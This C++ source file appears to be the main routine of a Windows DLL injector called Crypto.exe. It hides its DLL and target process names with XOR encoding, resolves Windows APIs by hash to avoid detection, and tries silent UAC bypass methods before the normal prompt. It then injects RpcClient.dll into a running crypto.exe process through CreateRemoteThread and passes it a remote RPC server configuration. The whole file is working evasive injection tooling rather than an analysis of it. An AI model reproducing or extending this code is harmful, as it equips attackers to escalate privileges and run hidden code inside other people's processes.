#include <Windows.h>
#include <stdio.h>

#include <cstring>
#include <cwchar>
#include <cwctype>
#include <iterator>

#include "api_table.h"
#include "crypto_options.h"
#include "diag_log.h"
#include "injector.h"
#include "rpc_client_config.h"
#include "uac.h"
#include "xor_strings.h"

#pragma comment(lib, "advapi32.lib")

namespace {

char kEncryptedDllPath[] = {
    0x08, 0x2A, 0x39, 0x19, 0x36, 0x33, 0x3F, 0x34,
    0x2E, 0x74, 0x3E, 0x36, 0x36, 0x5A, 0x00
};

wchar_t kEncryptedTargetProcess[] = {
    0x39, 0x28, 0x23, 0x2A, 0x2E, 0x35, 0x74, 0x3F,
    0x22, 0x3F, 0x5A, 0x00
};

bool BuildDllPath(char* dllName, size_t dllNameCapacity, wchar_t* dllPath, size_t dllPathCapacity) {
    const size_t dllNameLength = std::strlen(dllName);
    if (dllNameLength + 1 >= dllNameCapacity || dllNameLength + 1 > 32) {
        return false;
    }

    wchar_t executablePath[MAX_PATH * 2]{};
    const DWORD executableLength = GetModuleFileNameW(
        nullptr,
        executablePath,
        static_cast<DWORD>(std::size(executablePath)));
    if (executableLength == 0 || executableLength >= std::size(executablePath)) {
        return false;
    }

    wchar_t* separator = std::wcsrchr(executablePath, L'\\');
    if (separator == nullptr) {
        return false;
    }
    *(separator + 1) = L'\0';

    wchar_t wideDllName[32]{};
    for (size_t index = 0; index <= dllNameLength; ++index) {
        wideDllName[index] = static_cast<wchar_t>(
            static_cast<unsigned char>(dllName[index]));
    }

    const int written = swprintf_s(dllPath, dllPathCapacity, L"%s%s", executablePath, wideDllName);
    SecureZeroMemory(wideDllName, sizeof(wideDllName));
    return written > 0;
}

void WaitForExitPrompt() {
    printf("Press Enter to exit...\n");
    (void)getchar();
}

bool IsProcessElevated() {
    HANDLE token = nullptr;
    TOKEN_ELEVATION elevation{};
    DWORD returned = 0;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        return false;
    }

    const BOOL queried = GetTokenInformation(
        token,
        TokenElevation,
        &elevation,
        sizeof(elevation),
        &returned);
    CloseHandle(token);
    return queried != FALSE && elevation.TokenIsElevated != 0;
}

const char* InjectionStatusName(InjectionStatus status) {
    switch (status) {
    case InjectionStatus::Success:
        return "success";
    case InjectionStatus::TargetNotFound:
        return "target_not_found";
    case InjectionStatus::ConfigurationFailed:
        return "configuration_failed";
    case InjectionStatus::AccessDenied:
        return "access_denied";
    case InjectionStatus::OpenProcessFailed:
        return "open_process_failed";
    case InjectionStatus::AllocationFailed:
        return "allocation_failed";
    case InjectionStatus::WriteFailed:
        return "write_failed";
    case InjectionStatus::ThreadFailed:
        return "thread_failed";
    }
    return "unknown";
}

const wchar_t* FindForwardedArguments() {
    const wchar_t* cursor = GetCommandLineW();
    if (cursor == nullptr || *cursor == L'\0') {
        return L"";
    }

    if (*cursor == L'"') {
        ++cursor;
        while (*cursor != L'\0' && *cursor != L'"') {
            ++cursor;
        }
        if (*cursor == L'"') {
            ++cursor;
        }
    } else {
        while (*cursor != L'\0' && !std::iswspace(*cursor)) {
            ++cursor;
        }
    }

    while (*cursor != L'\0' && std::iswspace(*cursor)) {
        ++cursor;
    }
    return cursor;
}

}  // namespace

int main(int argc, char** argv) {
    CryptoOptions options;
    std::string optionError;
    if (!ParseCryptoOptions(argc, argv, options, optionError)) {
        printf("%s\n\n", optionError.c_str());
        PrintCryptoUsage();
        return 1;
    }
    if (options.showHelp) {
        PrintCryptoUsage();
        return 0;
    }

    const bool elevated = IsProcessElevated();
    CryptoDiagLog(
        "stage=process_start pid=%lu elevated=%d",
        GetCurrentProcessId(),
        elevated ? 1 : 0);

    // The hash-resolved API table must exist before any Api<> call, including
    // the ones the elevation path uses (registry policy, token type, COM).
    if (!InitializeApiTable()) {
        CryptoDiagLog("stage=api_init result=failed");
        printf("Init failed\n");
        WaitForExitPrompt();
        return 1;
    }
    CryptoDiagLog("stage=api_init result=ok");

    // Entry elevation: silent methods first, then the standard UAC consent
    // prompt. The elevated instance is verified to exist before this process
    // exits, so a cancelled or no-op elevation continues here with the
    // current token instead of leaving nothing behind.
    if (options.requestElevation && !elevated) {
        const ElevationResult elevation = EnsureElevatedForInjection(
            FindForwardedArguments());
        CryptoDiagLog("stage=elevate_request result=%d", static_cast<int>(elevation));
        if (elevation == ElevationResult::RelaunchedElevated) {
            return 0;
        }
        printf("Elevation unavailable; continuing with the current token.\n");
    }

    RpcClientConfig clientConfig{};
    std::string configError;
    if (!BuildRpcClientConfig(
            options.serverAddress,
            options.endpoint,
            clientConfig,
            configError)) {
        printf("%s\n", configError.c_str());
        WaitForExitPrompt();
        return 1;
    }

    char dllName[32]{};
    std::memcpy(dllName, kEncryptedDllPath, sizeof(kEncryptedDllPath));
    XorDecrypt(dllName, 14);

    wchar_t dllPath[MAX_PATH * 2]{};
    if (!BuildDllPath(dllName, sizeof(dllName), dllPath, std::size(dllPath))) {
        CryptoDiagLog("stage=dll_path result=failed");
        SecureZeroMemory(dllName, sizeof(dllName));
        printf("Failed to build DLL path\n");
        WaitForExitPrompt();
        return 1;
    }

    wchar_t targetProcessName[32]{};
    std::memcpy(targetProcessName, kEncryptedTargetProcess, sizeof(kEncryptedTargetProcess));
    XorDecrypt(targetProcessName, 11);

    CryptoDiagLog(
        "stage=inject_begin target=%ls dll=%ls",
        targetProcessName,
        dllPath);

    const DWORD dllAttributes = GetFileAttributesW(dllPath);
    if (dllAttributes == INVALID_FILE_ATTRIBUTES ||
        (dllAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0) {
        const DWORD error = GetLastError();
        CryptoDiagLog(
            "stage=dll_check result=missing dll=%ls error=%lu",
            dllPath,
            error);
        printf("RpcClient.dll was not found next to Crypto.exe.\n");
        printf("Expected: %ls\n", dllPath);
        SecureZeroMemory(dllName, sizeof(dllName));
        SecureZeroMemory(dllPath, sizeof(dllPath));
        SecureZeroMemory(targetProcessName, sizeof(targetProcessName));
        WaitForExitPrompt();
        return 1;
    }

    DWORD injectionError = 0;
    const InjectionStatus status = InjectLibraryIntoProcess(
        targetProcessName,
        dllPath,
        clientConfig,
        &injectionError,
        options.elevatedInstance);
    CryptoDiagLog(
        "stage=inject_result status=%s error=%lu",
        InjectionStatusName(status),
        injectionError);

    SecureZeroMemory(dllName, sizeof(dllName));
    SecureZeroMemory(dllPath, sizeof(dllPath));
    SecureZeroMemory(targetProcessName, sizeof(targetProcessName));
    SecureZeroMemory(&clientConfig, sizeof(clientConfig));

    if (status == InjectionStatus::Success) {
        printf("Injection successful. Keeping process alive. Press Enter to exit...\n");
        (void)getchar();
        return 0;
    }

    switch (status) {
    case InjectionStatus::TargetNotFound:
        printf("Target process \"crypto.exe\" is not running.\n");
        printf("Start the target first, then run Crypto.exe.\n");
        break;
    case InjectionStatus::ConfigurationFailed:
        printf("Could not publish RPC client configuration (error %lu).\n", injectionError);
        break;
    case InjectionStatus::AccessDenied:
        // Do not relaunch through UAC here: that was the Windows 11 failure
        // mode (the loader exited while Windows showed a consent prompt).
        // Report the real cause and let the operator decide.
        printf("Access denied while opening the target process.\n");
        printf("The target runs at a higher integrity level than this process.\n");
        printf("Start the target at the same level, or right-click Crypto.exe\n");
        printf("and choose \"Run as administrator\" on purpose.\n");
        break;
    case InjectionStatus::OpenProcessFailed:
        printf("OpenProcess failed (error %lu).\n", injectionError);
        break;
    case InjectionStatus::AllocationFailed:
        printf("VirtualAllocEx failed (error %lu).\n", injectionError);
        break;
    case InjectionStatus::WriteFailed:
        printf("WriteProcessMemory failed (error %lu).\n", injectionError);
        break;
    case InjectionStatus::ThreadFailed:
        printf("CreateRemoteThread failed (error %lu).\n", injectionError);
        break;
    default:
        printf("Injection failed (error %lu).\n", injectionError);
        break;
    }

    WaitForExitPrompt();
    return 1;
}
